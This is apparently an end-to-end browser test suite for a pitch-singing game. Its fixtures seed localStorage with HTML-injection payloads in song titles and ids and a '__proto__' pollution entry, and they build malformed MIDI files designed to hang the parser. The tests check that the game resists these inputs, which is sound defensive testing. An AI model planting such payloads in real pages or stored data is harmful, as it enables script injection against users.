}

async function flowEmbedded() {
  const out = [];
  const game = await serveDir(path.join(root, 'dist/site'));
  const hostDir = path.join(work, 'host');
  fs.mkdirSync(hostDir, { recursive: true });
  const src = `http://127.0.0.1:${game.address().port}/index.html`;
  const frameCss = '<style>html,body{height:100%;margin:0;background:#000}iframe{border:0;width:100%;height:100%;display:block}</style>';
  fs.writeFileSync(path.join(hostDir, 'sandboxed.html'), `<!DOCTYPE html><title>host</title>${frameCss}<iframe sandbox="allow-scripts" src="${src}"></iframe>`);
  fs.writeFileSync(path.join(hostDir, 'plain.html'), `<!DOCTYPE html><title>host</title>${frameCss}<iframe src="${src}"></iframe>`);
  const host = await serveDir(hostDir);
  try {
    for (const variant of ['sandboxed', 'plain']) {
      const browser = await launch({ args: BASE_ARGS });
      try {
        const context = await browser.newContext({ viewport: { width: 390, height: 780 }, deviceScaleFactor: 1, hasTouch: true });
        const page = await context.newPage();
        const problems = [];
        page.on('console', (m) => {
          if (m.type() === 'error' || m.type() === 'warning') problems.push(`${m.type()}: ${m.text()}`);
        });
        page.on('pageerror', (e) => problems.push(`pageerror: ${e.message}`));
        await page.goto(`http://localhost:${host.address().port}/${variant}.html`);
        const frame = await (await page.waitForSelector('iframe')).contentFrame();
        await frame.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
        await sleep(600);
        const m = await frame.evaluate(() => ({
          note: document.querySelector('#micNote').innerText,
          noteShown: !document.querySelector('#micNote').hidden,
          micDisabled: document.querySelector('#modes button[data-mode="mic"]').disabled,
          mode: window.__zx.settings.mode,
          toast: document.querySelector('#toast').hidden ? '' : document.querySelector('#toast').innerText,
          songs: document.querySelectorAll('button.song').length,
        }));
        if (wantShots) await page.screenshot({ path: path.join(work, 'shots', `embedded-${variant}-menu.png`) });
        out.push([`${variant}: the song list appears`, m.songs === songs.length, `${m.songs}`]);
        out.push([`${variant}: says plainly that the viewer blocks the microphone`, m.noteShown && /viewer blocks it/.test(m.note), m.note]);
        out.push([`${variant}: instrument play is switched off, touch is selected`, m.micDisabled && m.mode === 'touch', `${m.micDisabled} ${m.mode}`]);
        out.push([`${variant}: the scenery picture loads from its own file`, !/could not be loaded/.test(m.toast), m.toast]);
        await frame.click('button.song[data-id="warm-up"]');
        await frame.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
        const box = await (await page.$('iframe')).boundingBox();
        await page.mouse.move(box.x + box.width / 2, box.y + box.height * 0.5);
        await page.mouse.down();
        await sleep(700);
        const st = await frame.evaluate(() => ({ on: window.__zx.game.touch.on, voiced: window.__zx.game.voiced, beat: window.__zx.game.beat, ctx: window.__zx.audio.ctx.state }));
        if (wantShots) await page.screenshot({ path: path.join(work, 'shots', `embedded-${variant}-play.png`) });
        await page.mouse.up();
        out.push([`${variant}: pressing on the scene plays a note and the song runs`, st.on && st.voiced && st.beat > 0.3 && st.ctx === 'running', JSON.stringify(st)]);
        out.push([`${variant}: no console errors`, problems.length === 0, problems.join(' | ')]);
      } finally {
        await browser.close();
      }
    }
  } finally {
    game.close();
    host.close();
  }
  return out;
}

async function flowOwnSongs() {
  const out = [];
  const s = await open({ viewport: { width: 900, height: 700 } });
  try {
    const { page } = s;
    await page.setInputFiles('#midiFile', { name: 'notes.mid', mimeType: 'audio/midi', buffer: Buffer.from('these are not the bytes of a MIDI file') });
    await page.waitForFunction(() => !document.querySelector('#problem').hidden, null, { timeout: 8000 });
    const msg = await page.evaluate(() => document.querySelector('#problemText').innerText);
    out.push(['own songs: a file that is not MIDI is refused with a reason', /not a MIDI file/.test(msg), msg]);
    await page.click('#problemBack');

    await page.setInputFiles('#midiFile', { name: 'silent-night.mid', mimeType: 'audio/midi', buffer: Buffer.from(midiOf('silent-night')) });
    await page.waitForFunction(() => !document.querySelector('#import').hidden, null, { timeout: 8000 });
    await page.fill('#importName', 'Stille Nacht <b>');
    await page.click('#importAdd');
    const after = await page.evaluate(() => ({
      own: window.__zx.songs.filter((x) => x.custom).map((x) => x.title),
      html: document.querySelector('.own .song .t').innerHTML,
      toast: document.querySelector('#toast').innerText,
    }));
    out.push(['own songs: the tune is added under the name given', after.own.length === 1 && after.own[0] === 'Stille Nacht <b>', JSON.stringify(after.own)]);
    out.push(['own songs: the name is shown as text, not markup', after.html === 'Stille Nacht &lt;b&gt;', after.html]);
    if (wantShots) await page.screenshot({ path: path.join(work, 'shots', 'own-songs.png'), fullPage: false });

    await page.reload();
    await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0);
    const kept = await page.evaluate(() => {
      const own = window.__zx.songs.filter((x) => x.custom);
      return { n: own.length, notes: own[0] ? own[0].notes.length : 0, beats: own[0] ? own[0].beatsPerBar : 0 };
    });
    out.push(['own songs: still there after a reload, with its notes', kept.n === 1 && kept.notes === songById('silent-night').notes.length && kept.beats === 3, JSON.stringify(kept)]);

    // it plays
    await page.click('#modes button[data-mode="listen"]');
    await page.click('.own button.song');
    await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
    await sleep(1500);
    const st = await state(page);
    out.push(['own songs: the imported tune plays', st.state === 'playing' && st.beat > 0.5, JSON.stringify({ state: st.state, beat: st.beat })]);
    await page.keyboard.press('Escape');
    await page.waitForFunction(() => window.__zx.game.state === 'paused');
    await page.click('#btnQuit');

    await page.click('.own button.rm');
    const gone = await page.evaluate(() => ({ n: window.__zx.songs.filter((x) => x.custom).length, cards: document.querySelectorAll('.own').length }));
    await page.reload();
    await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0);
    const still = await page.evaluate(() => window.__zx.songs.filter((x) => x.custom).length);
    out.push(['own songs: Remove takes it away for good', gone.n === 0 && gone.cards === 0 && still === 0, `${JSON.stringify(gone)} ${still}`]);
    out.push(['own songs: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }
  return out;
}

// The ship's own feedback. Fly in touch mode at set distances from the note (the pitch is
// set from inside the page, so the distance is exact) and watch the engines answer.
async function flowEngines() {
  const out = [];
  const start = async (page) => {
    await page.evaluate(async () => {
      const zx = window.__zx;
      zx.settings.speed = 0.6;
      zx.settings.tol = 'normal';
      await zx.audio.unlock();
      window.__drive = { on: false, cents: 0 };
      const tick = () => {
        const g = zx.game;
        if (g.song && (g.state === 'countin' || g.state === 'playing')) g.setTouch(window.__drive.on, g.song.notes[g.targetIdx].midi + window.__drive.cents / 100);
        requestAnimationFrame(tick);
      };
      requestAnimationFrame(tick);
      await zx.startSong(
        zx.songs.find((x) => x.id === 'silent-night'),
        'touch'
      );
    });
    await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 30000 });
  };
  const drive = (page, on, cents) => page.evaluate(({ on, cents }) => Object.assign(window.__drive, { on, cents }), { on, cents });
  // Let the sparks of the last setting die away, then take the middle reading of a second.
  const reading = async (page) => {
    await sleep(1500);
    return page.evaluate(async () => {
      const r = window.__zx.renderer;
      const glow = [];
      const n = [];
      const colors = new Set();
      const t0 = performance.now();
      while (performance.now() - t0 < 1000) {
        glow.push(r.glow);
        n.push(r.sparks.n);
        for (let i = 0; i < r.sparks.n; i++) colors.add(r.sparks.color[i]);
        await new Promise((res) => setTimeout(res, 50));
      }
      const mid = (a) => a.slice().sort((x, y) => x - y)[Math.floor(a.length / 2)];
      return { glow: mid(glow), sparks: mid(n), colors: colors.size, bursts: r.bursts };
    });
  };
  const show = (m) => `engines ${m.glow.toFixed(2)}, ${m.sparks} sparks`;

  const s = await open({ viewport: { width: 900, height: 600 } });
  let full;
  try {
    const { page } = s;
    await start(page);
    const shot = async (tag) => {
      if (wantShots) await page.screenshot({ path: path.join(work, 'shots', `engines-${tag}.png`) });
    };
    await drive(page, true, 0);
    const on = await reading(page);
    await shot('on-the-note');
    await drive(page, true, 30);
    const in30 = await reading(page);
    await drive(page, true, -60);
    const near = await reading(page);
    await shot('60-cents-off');
    await drive(page, true, 150);
    const off = await reading(page);
    await drive(page, false, 0);
    const silent = await reading(page);
    await shot('silent');
    full = on;
    out.push(['engines: full burn and the most sparks dead on the note', on.glow >= 0.95 && on.sparks >= 50, show(on)]);
    out.push(['engines: dimmer 30 cents off (still in tune)', within(in30.glow, 0.65, 0.82) && in30.sparks < on.sparks * 0.8 && in30.sparks >= 25, show(in30)]);
    out.push(['engines: dimmer again 60 cents off (close)', within(near.glow, 0.35, 0.52) && near.sparks < in30.sparks * 0.7 && near.sparks >= 8, show(near)]);
    out.push(['engines: a glimmer 150 cents off', off.glow > 0 && off.glow <= 0.2 && off.sparks <= 6, show(off)]);
    out.push(['engines: out, and no sparks, when nothing is played', silent.glow === 0 && silent.sparks === 0, show(silent)]);
    out.push(['engines: the sparks are red, green and gold', on.colors === 3, `${on.colors} colours`]);

    // back onto the note: a ring of sparks as the pitch locks on
    await drive(page, true, 0);
    await sleep(500);
    const after = await page.evaluate(() => window.__zx.renderer.bursts);
    out.push(['engines: a burst of sparks when the pitch locks on', after === silent.bursts + 1, `${silent.bursts} → ${after}`]);

    // paused: the sparks hold still
    await sleep(700);
    await page.keyboard.press('Escape');
    await page.waitForFunction(() => window.__zx.game.state === 'paused');
    const frozen = () =>
      page.evaluate(() => {
        const r = window.__zx.renderer;
        return JSON.stringify([r.sparks.n, r.sparks.x[0], r.sparks.y[0], r.sparks.age[0], r.glow]);
      });
    const p1 = await frozen();
    await sleep(800);
    const p2 = await frozen();
    out.push(['engines: flames and sparks hold still while paused', p1 === p2 && JSON.parse(p1)[0] > 20, p1 === p2 ? `${JSON.parse(p1)[0]} sparks held` : `${p1} → ${p2}`]);
    out.push(['engines: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }

  // a device that asks for less motion gets fewer sparks, no flicker and no bursts
  const c = await open({ viewport: { width: 900, height: 600 }, reducedMotion: 'reduce' });
  try {
    const { page } = c;
    await start(page);
    await drive(page, true, 0);
    const calm = await reading(page);
    const flag = await page.evaluate(() => window.__zx.renderer.calm);
    out.push(['engines (reduced motion): the setting is noticed', flag === true, String(flag)]);
    out.push(['engines (reduced motion): still a full burn, with under half the sparks', calm.glow >= 0.95 && calm.sparks >= 8 && calm.sparks < full.sparks * 0.5, `${show(calm)} against ${full.sparks}`]);
    out.push(['engines (reduced motion): no bursts', calm.bursts === 0, `${calm.bursts}`]);
    out.push(['engines (reduced motion): no console errors', c.problems.length === 0, c.problems.join(' | ')]);
  } finally {
    await c.browser.close();
  }
  return out;
}

// What is in the browser's storage is not the game's own word: other pages at the same
// address can write there, and so can an older version of the game. Put damaged and hostile
// things there before the page loads, and see that it starts all the same.
function seedHostileStore() {
  const tune = (id, extra) => ({
    id,
    title: 'Kept tune',
    bpm: 100,
    beatsPerBar: 4,
    pickup: 0,
    n: [
      [60, 0, 1],
      [62, 1, 1],
      [64, 2, 2],
    ],
    ...extra,
  });
  const text = JSON.stringify({
    settings: { mode: 'touch', speed: 1e9, tol: 'none', guide: 7, guideVol: 50, metronome: 'yes', anchor: null, strip: 'sideways', offsetMs: 1e6 },
    best: {
      'warm-up': { touch: { acc: 0.5, stars: 99 } },
      'silent-night': { touch: { acc: 0.8, stars: 2 } },
    },
    custom: [
      tune('my-hang1', { beatsPerBar: null }), // this one hung the page on every visit
      tune('my-hang2', { beatsPerBar: 0 }),
      tune('my-hang3', { beatsPerBar: -1, pickup: 'x' }),
      tune('my-bad1', {
        n: [
          [60, 0, 1],
          [62, 0, 1],
        ],
      }),
      tune('my-bad2', { n: 'notes' }),
      tune('<img src=x onerror=alert(1)>', {}),
      tune('my-long', { n: [[60, 0, 1e9]] }),
      tune('my-title', { title: '<img src=x onerror="window.__injected=1">' }),
      null,
      5,
      'x',
    ],
  }).replace('"best":{', '"best":{"__proto__":{"touch":{"acc":1,"stars":3},"polluted":true},');
  try {
    window.localStorage.setItem('zaxxatone:v1', text);
  } catch {
    /* no storage: nothing to test */
  }
}
// What the game kept under its earlier name, as a browser that played it then would have it.
function seedOldStore() {
  try {
    if (window.localStorage.getItem('zaxxatone:v1') !== null || window.localStorage.getItem('pitch-pilot:v1') !== null) return;
    window.localStorage.setItem(
      'pitch-pilot:v1',
      JSON.stringify({
        settings: { mode: 'listen', speed: 0.8, tol: 'tight', guide: 'hold', guideVol: 0.4, metronome: true, offsetMs: 40 },
        best: { 'warm-up': { touch: { acc: 0.91, stars: 3 } } },
        custom: [
          {
            id: 'my-old1',
            title: 'From before',
            bpm: 96,
            beatsPerBar: 3,
            pickup: 1,
            n: [
              [67, 0, 1],
              [72, 1, 2],
              [71, 3, 1],
              [69, 4, 3],
            ],
          },
        ],
      }),
    );
  } catch {
    /* no storage: nothing to test */
  }
}

async function flowStoredData() {
  const out = [];
  let s = await open({ viewport: { width: 900, height: 700 }, init: seedHostileStore });
  try {
    const { page } = s;
    const seen = await page.evaluate(() => {
      const zx = window.__zx;
      const card = (id) => {
        const el = document.querySelector(`button.song[data-id="${id}"]`);
        return el ? el.innerText.replace(/\s+/g, ' ') : null;
      };
      return {
        own: zx.songs.filter((x) => x.custom).map((x) => [x.id, x.beatsPerBar, x.pickup, x.bars.length]),
        settings: { ...zx.settings },
        cards: document.querySelectorAll('button.song').length,
        songs: zx.songs.length,
        polluted: [{}.polluted, {}.touch, {}.mic].map((v) => typeof v),
        injected: typeof window.__injected,
        img: document.querySelectorAll('#songs img').length,
        title: (document.querySelector('button.song[data-id="my-title"] .t') || {}).textContent,
        warmUp: card('warm-up'),
        silentNight: card('silent-night'),
      };
    });
    out.push(['stored data: the page starts, with every song on a card', seen.songs === songs.length + 4 && seen.cards === seen.songs, `${seen.songs} songs, ${seen.cards} cards`]);
    out.push([
      'stored data: tunes with a broken bar length are put right (they used to hang the page), unusable ones are dropped',
      JSON.stringify(seen.own) === JSON.stringify([['my-hang1', 4, 0, 1], ['my-hang2', 4, 0, 1], ['my-hang3', 4, 0, 1], ['my-title', 4, 0, 1]]),
      JSON.stringify(seen.own),
    ]);
    const st = seen.settings;
    out.push([
      'stored data: options out of range are brought back in',
      st.speed === 1 && st.tol === 'normal' && st.guide === 'ping' && st.guideVol === 1 && st.metronome === false && st.anchor === 'centre' && st.strip === 'left' && st.offsetMs === 250,
      JSON.stringify(st),
    ]);
    out.push(['stored data: a "__proto__" entry reaches nothing', seen.polluted.every((t) => t === 'undefined'), seen.polluted.join(' ')]);
    out.push(['stored data: a score with 99 stars is not a score; a real one is shown', !/%/.test(seen.warmUp) && /80\s*%/.test(seen.silentNight), `${seen.warmUp} | ${seen.silentNight}`]);
    out.push(['stored data: a title with markup in it is shown as text', seen.injected === 'undefined' && seen.img === 0 && /^<img/.test(seen.title || ''), `${seen.title}`]);
    // one of the repaired tunes plays
    await page.click('#modes button[data-mode="listen"]');
    await page.click('button.song[data-id="my-hang1"]');
    await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
    await sleep(800);
    const play = await state(page);
    out.push(['stored data: a repaired tune plays', play.state === 'playing' && play.beat > 0.2, JSON.stringify({ state: play.state, beat: play.beat })]);
    // and what the game writes back is the cleaned form
    const back = await page.evaluate(() => JSON.parse(window.localStorage.getItem('zaxxatone:v1')));
    out.push([
      'stored data: what is written back is the cleaned form',
      back.custom.length === 4 && back.custom.every((c) => c.beatsPerBar === 4) && back.settings.speed === 1 && Object.keys(back.best).join() === 'silent-night',
      JSON.stringify({ custom: back.custom.map((c) => c.id), best: Object.keys(back.best), speed: back.settings.speed }),
    ]);
    out.push(['stored data: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }

  // text that is not JSON at all, and JSON that is not an object
  for (const [tag, text] of [
    ['not JSON', '{"settings":'],
    ['a list', '[1,2,3]'],
    ['a number', '7'],
    ['null', 'null'],
  ]) {
    s = await open({ viewport: { width: 640, height: 400 }, init: `try { localStorage.setItem('zaxxatone:v1', ${JSON.stringify(text)}); } catch {}` });
    try {
      const n = await s.page.evaluate(() => document.querySelectorAll('button.song').length);
      out.push([`stored data (${tag}): the page starts with its own songs`, n === songs.length && s.problems.length === 0, `${n} cards ${s.problems.join(' | ')}`]);
    } finally {
      await s.browser.close();
    }
  }

  // what was kept under the game's earlier name is carried over
  s = await open({ viewport: { width: 900, height: 700 }, init: seedOldStore });
  try {
    const { page } = s;
    const look = () =>
      page.evaluate(() => {
        const zx = window.__zx;
        const el = document.querySelector('button.song[data-id="warm-up"]');
        return {
          mode: zx.settings.mode,
          speed: zx.settings.speed,
          tol: zx.settings.tol,
          own: zx.songs.filter((x) => x.custom).map((x) => [x.title, x.notes.length, x.beatsPerBar, x.pickup]),
          card: el ? el.innerText.replace(/\s+/g, ' ') : '',
          now: window.localStorage.getItem('zaxxatone:v1') !== null,
          old: window.localStorage.getItem('pitch-pilot:v1') !== null,
        };
      });
    const want = (v) => v.mode === 'listen' && v.speed === 0.8 && v.tol === 'tight' && JSON.stringify(v.own) === JSON.stringify([['From before', 4, 3, 1]]);
    const first = await look();
    out.push(['earlier name: options and the added tune are carried over', want(first), JSON.stringify(first)]);
    out.push(['earlier name: they are now kept under the new name, and the old copy is left alone', first.now && first.old, `${first.now} ${first.old}`]);
    await page.reload();
    await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0);
    const second = await look();
    out.push(['earlier name: still there on the next visit', want(second), JSON.stringify(second)]);
    out.push(['earlier name: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }
  return out;
}

// Damaged and hostile MIDI files, through the real file picker. Each of these once hung or
// crashed the page (the first of them on every later visit too).
async function flowHostileMidi() {
  const out = [];
  const u32 = (v) => [(v >>> 24) & 255, (v >>> 16) & 255, (v >>> 8) & 255, v & 255];
  const chars = (text) => [...text].map((c) => c.charCodeAt(0));
  const header = (tracks, division) => [...chars('MThd'), ...u32(6), 0, 1, (tracks >> 8) & 255, tracks & 255, (division >> 8) & 255, division & 255];
  const track = (body, declared = body.length) => [...chars('MTrk'), ...u32(declared), ...body];
  const END = [0x00, 0xff, 0x2f, 0x00];
  const scale = [];
  for (let i = 0; i < 8; i++) scale.push(0x00, 0x90, 60 + i, 100, 0x83, 0x60, 0x80, 60 + i, 0); // a beat each at 480 ticks
  scale.push(...END);
  // 1: stops inside a time signature. 2: one key struck 300,000 times and never released.
  // 3: six notes, each the longest wait the format can state after the one before.
  const cutShort = Uint8Array.from([...header(2, 480), ...track(scale), ...track([0x00, 0xff, 0x58, 0x04], 8)]);
  const stuck = new Uint8Array(22 + 1 + 3 * 300000 + 4);
  stuck.set([...header(1, 480), ...chars('MTrk'), ...u32(1 + 3 * 300000 + 4), 0x00, 0x90, 60, 100]);
  for (let i = 1, at = 26; i < 300000; i++, at += 3) stuck.set([0x01, 60, 100], at);
  stuck.set(END, stuck.length - 4);
  const farBody = [];
  for (let i = 0; i < 6; i++) farBody.push(0xff, 0xff, 0xff, 0x7f, 0x90, 60 + i, 100, 0x83, 0x60, 0x80, 60 + i, 0);
  const far = Uint8Array.from([...header(1, 1), ...track(farBody.concat(END))]);

  const s = await open({ viewport: { width: 900, height: 700 } });
  try {
    const { page } = s;
    // the page must stay alive: a timer inside it keeps counting while each file is read,
    // and notes the longest it was ever kept waiting for its turn
    await page.evaluate(() => {
      window.__beats = 0;
      window.__stall = 0;
      let last = performance.now();
      setInterval(() => {
        const now = performance.now();
        window.__stall = Math.max(window.__stall, now - last);
        last = now;
        window.__beats++;
      }, 50);
    });
    const give = async (name, bytes) => {
      const t0 = Date.now();
      await page.setInputFiles('#midiFile', { name, mimeType: 'audio/midi', buffer: Buffer.from(bytes) });
      await page.waitForFunction(() => !document.querySelector('#import').hidden || !document.querySelector('#problem').hidden, null, { timeout: 15000 });
      return {
        ms: Date.now() - t0,
        ...(await page.evaluate(() => ({
          sheet: !document.querySelector('#import').hidden,
          info: document.querySelector('#importInfo').textContent,
          problem: document.querySelector('#problem').hidden ? '' : document.querySelector('#problemText').innerText,
          canAdd: !document.querySelector('#importAdd').disabled,
        }))),
      };
    };
    const own = () => page.evaluate(() => window.__zx.songs.filter((x) => x.custom).map((x) => ({ id: x.id, notes: x.notes.length, bpb: x.beatsPerBar, bars: x.bars.length, beats: x.totalBeats })));

    const a = await give('cut-short.mid', cutShort);
    out.push(['damaged file (cut inside its time signature): read as the eight notes it has', a.sheet && a.canAdd && /^8 notes/.test(a.info), `${a.info} ${a.problem}`]);
    await page.click('#importAdd');
    const afterA = await own();
    out.push(['damaged file: added with a real bar length', afterA.length === 1 && afterA[0].bpb === 4 && afterA[0].bars === 2, JSON.stringify(afterA)]);

    const b = await give('stuck-key.mid', stuck);
    out.push(['300,000 notes left sounding: answered in under five seconds, not minutes', b.ms < 5000 && (b.sheet || b.problem !== ''), `${b.ms} ms: ${b.sheet ? b.info : b.problem}`]);
    await page.click(b.sheet ? '#importCancel' : '#problemBack');

    const c = await give('far-apart.mid', far);
    out.push(['notes a thousand million beats apart: only the first part is used, and the page says so', c.sheet && c.canAdd && /only the first part/.test(c.info), `${c.info} ${c.problem}`]);
    await page.click('#importAdd');
    const afterC = await own();
    out.push(['notes far apart: the tune added is within the limits', afterC.length === 2 && afterC[1].beats <= 5000 && afterC[1].bars <= 5000, JSON.stringify(afterC[1])]);

    const d = await give('not-midi.mid', Uint8Array.from(chars('MThd nonsense that only begins like a MIDI file')));
    out.push(['nonsense behind a MIDI header: refused with a reason', !d.sheet && d.problem.length > 10, d.problem]);
    await page.click('#problemBack');

    // alive means the timer is still ticking now and was never held up for long; how many
    // ticks there were says only how quickly the files were dealt with
    const before = await page.evaluate(() => window.__beats);
    await page.waitForFunction((n) => window.__beats > n, before, { timeout: 5000 }).catch(() => {});
    const alive = await page.evaluate(() => ({ beats: window.__beats, stall: Math.round(window.__stall) }));
    out.push(['damaged files: the page stayed alive throughout', alive.beats > before && alive.stall < 3000, `${alive.beats} ticks, longest wait ${alive.stall} ms`]);

    // the visit after: this is where the first file used to hang the page for good
    await page.reload();
    await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
    const later = await own();
    const cards = await page.evaluate(() => document.querySelectorAll('.own button.song').length);
    out.push(['damaged files: the page starts again on the next visit, with both tunes', later.length === 2 && cards === 2 && later[0].bpb === 4, `${JSON.stringify(later)} ${cards} cards`]);
    await page.click('#modes button[data-mode="listen"]');
    await page.click(`button.song[data-id="${later[0].id}"]`);
    await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
    await sleep(700);
    const st = await state(page);
    out.push(['damaged files: the tune from the cut-off file plays', st.state === 'playing' && st.beat > 0.2, JSON.stringify({ state: st.state, beat: st.beat })]);
    out.push(['damaged files: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }
  return out;
}

// The web page is also an app: a manifest and an icon to put it on a Home Screen or desktop
// with, and a service worker that lets it open with no network. Only the page served from the
// web has them; the one-file game does not.
async function flowInstallable() {
  const out = [];
  const site = await serveDir(path.join(root, 'dist/site'));
  const base = `http://127.0.0.1:${site.address().port}`;
  const pngSize = (buf) => (buf.toString('latin1', 1, 4) === 'PNG' ? `${buf.readUInt32BE(16)}x${buf.readUInt32BE(20)}` : 'not a png');
  const get = async (rel) => {
    const res = await fetch(`${base}/${rel}`);
    return { ok: res.ok, buf: Buffer.from(await res.arrayBuffer()) };
  };
  const browser = await launch({ args: BASE_ARGS });
  try {
    // ---- the manifest and its icons
    const man = await get('manifest.webmanifest');
    let m = {};
    try {
      m = JSON.parse(man.buf.toString('utf8'));
    } catch {
      /* checked below */
    }
    out.push(['the manifest names the game, opens it as an app from its own address, in the colours of the page', man.ok && m.name === 'Zaxxatone' && m.display === 'standalone' && m.start_url === './' && m.scope === './' && m.theme_color === '#060a1c' && m.background_color === '#060a1c', JSON.stringify(m).slice(0, 160)]);
    const sizes = [];
    let allThere = true;
    for (const icon of m.icons || []) {
      const f = await get(icon.src);
      allThere = allThere && f.ok;
      sizes.push(`${icon.purpose}:${pngSize(f.buf)}=${icon.sizes}`);
      if (pngSize(f.buf) !== icon.sizes) allThere = false;
    }
    const purposes = (m.icons || []).map((i) => `${i.purpose}${i.sizes}`).sort().join(' ');
    out.push(['its icons are all there, the sizes they say, with the 192 and 512 an installable page needs, and a maskable one', allThere && purposes === 'any192x192 any512x512 maskable512x512', sizes.join(' ')]);
    const apple = await get('icons/apple-touch-icon.png');
    out.push(['the Home Screen icon of an iPhone is 180 by 180 and has no transparency', apple.ok && pngSize(apple.buf) === '180x180' && apple.buf[25] === 2, `${pngSize(apple.buf)} colour type ${apple.buf[25]}`]);

    // ---- the page: links, worker, offline
    const context = await browser.newContext({ viewport: { width: 700, height: 500 }, deviceScaleFactor: 1 });
    const page = await context.newPage();
    const problems = [];
    page.on('console', (x) => {
      if (x.type() === 'error' || x.type() === 'warning') problems.push(`${x.type()}: ${x.text()}`);
    });
    page.on('pageerror', (e) => problems.push(`pageerror: ${e.message}`));
    await page.goto(`${base}/index.html`);
    await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
    const head = await page.evaluate(() => ({
      manifest: (document.querySelector('link[rel="manifest"]') || {}).href || '',
      touch: (document.querySelector('link[rel="apple-touch-icon"]') || {}).href || '',
      capable: (document.querySelector('meta[name="apple-mobile-web-app-capable"]') || {}).content || '',
      policy: (document.querySelector('meta[http-equiv="Content-Security-Policy"]') || {}).content || '',
    }));
    out.push(['the page links its manifest and the icon, and asks Safari to open it as an app', head.manifest === `${base}/manifest.webmanifest` && head.touch === `${base}/icons/apple-touch-icon.png` && head.capable === 'yes', JSON.stringify(head).slice(0, 200)]);
    // the one-file game's policy, with the two changes the site needs and no others
    const masked = (s) => s.replace(/'sha256-[^']*'/g, 'hash');
    const oneFile = (fs.readFileSync(path.join(root, 'dist/zaxxatone.html'), 'utf8').match(/http-equiv="Content-Security-Policy" content="([^"]*)"/) || [])[1] || '';
    const expected = masked(oneFile).replace("img-src data:;", "img-src 'self' data:; manifest-src 'self'; worker-src 'self';");
    out.push(['its policy is the one-file game\'s, with pictures from its own address and the manifest and the worker from there, and nothing else', oneFile !== '' && masked(head.policy) === expected && expected !== masked(oneFile), masked(head.policy)]);
    await page.evaluate(() => navigator.serviceWorker.ready.then(() => true));
    await page.reload();
    await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0 && navigator.serviceWorker.controller, null, { timeout: 15000 });
    // addresses that are not among the game's own files are not kept: the one-file copy, and
    // the page with a query on it
    const other = await context.newPage();
    for (const rel of ['zaxxatone.html', 'index.html?from=test']) {
      await other.goto(`${base}/${rel}`);
      await other.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
    }
    await other.close();
    await sleep(300);
    const kept = await page.evaluate(async () => {
      const names = await caches.keys();
      const files = [];
      for (const n of names) for (const r of await (await caches.open(n)).keys()) files.push(new URL(r.url).pathname);
      return { names, files: files.sort() };
    });
    const want = ['/', '/atlas.png', '/icons/apple-touch-icon.png', '/icons/icon-192.png', '/icons/icon-32.png', '/icons/icon-512.png', '/icons/maskable-512.png', '/index.html', '/manifest.webmanifest'];
    out.push(['one cache of the game\'s own files, and only those, is kept', kept.names.length === 1 && /^zaxxatone-[0-9a-f]{12}$/.test(kept.names[0]) && kept.files.filter((f) => !want.includes(f)).length === 0 && want.every((f) => kept.files.includes(f)), kept.names.join(' ') + ' ' + kept.files.join(' ')]);
    const diag = await page.evaluate(() => window.__zx.diagnostics());
    out.push(['the diagnostics say that the copy for offline use is ready, and that this is a browser tab', /app: in a browser tab; copy for offline use: ready/.test(diag), (diag.match(/app: .*/) || [''])[0]]);

    await context.setOffline(true);
    await page.reload();
    await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
    await sleep(600);
    const off = await page.evaluate(() => ({
      cards: document.querySelectorAll('button.song').length,
      toast: document.querySelector('#toast').hidden ? '' : document.querySelector('#toast').innerText,
      art: !!window.__zx.renderer && !!document.querySelector('#stage'),
    }));
    out.push(['with no network the page opens from the kept copy: the songs, and the scenery art without complaint', off.cards === songs.length && off.toast === '', JSON.stringify(off)]);
    // and a tune can be flown from it
    await page.evaluate(() => {
      window.__zx.settings.mode = 'touch';
      window.__zx.startSong(window.__zx.songs[0]);
    });
    await sleep(1500);
    const flying = await page.evaluate(() => ({ playing: !!window.__zx.game.run, hud: !document.querySelector('#hud').hidden }));
    out.push(['and a tune starts and runs offline', flying.playing && flying.hud, JSON.stringify(flying)]);
    // an address under the game's that was never kept is sent to the front page, with its art
    await page.goto(`${base}/some/where/else`);
    await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
    await sleep(600);
    const lost = await page.evaluate(() => ({ at: location.pathname, toast: document.querySelector('#toast').hidden ? '' : document.querySelector('#toast').innerText }));
    out.push(['offline, an address that was never kept opens the front page, art and all', lost.at === '/' && lost.toast === '', JSON.stringify(lost)]);
    await context.setOffline(false);
    out.push(['none of it raised an error or a warning', problems.length === 0, problems.slice(0, 3).join(' | ')]);
    await context.close();

    // ---- the pages that are not the web page have none of it
    const plain = await browser.newContext({ viewport: { width: 700, height: 500 }, deviceScaleFactor: 1 });
    const p2 = await plain.newPage();
    const quiet = [];
    p2.on('console', (x) => {
      if (x.type() === 'error' || x.type() === 'warning') quiet.push(x.text());
    });
    await p2.goto(pageUrl);
    await p2.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
    await sleep(300);
    const one = await p2.evaluate(async () => ({
      manifest: !!document.querySelector('link[rel="manifest"]'),
      // a page opened from disk may not even ask: that is as good as none
      workers: await (async () => {
        try {
          return (await navigator.serviceWorker.getRegistrations()).length;
        } catch {
          return 0;
        }
      })(),
      row: document.querySelector('#installRow').hidden,
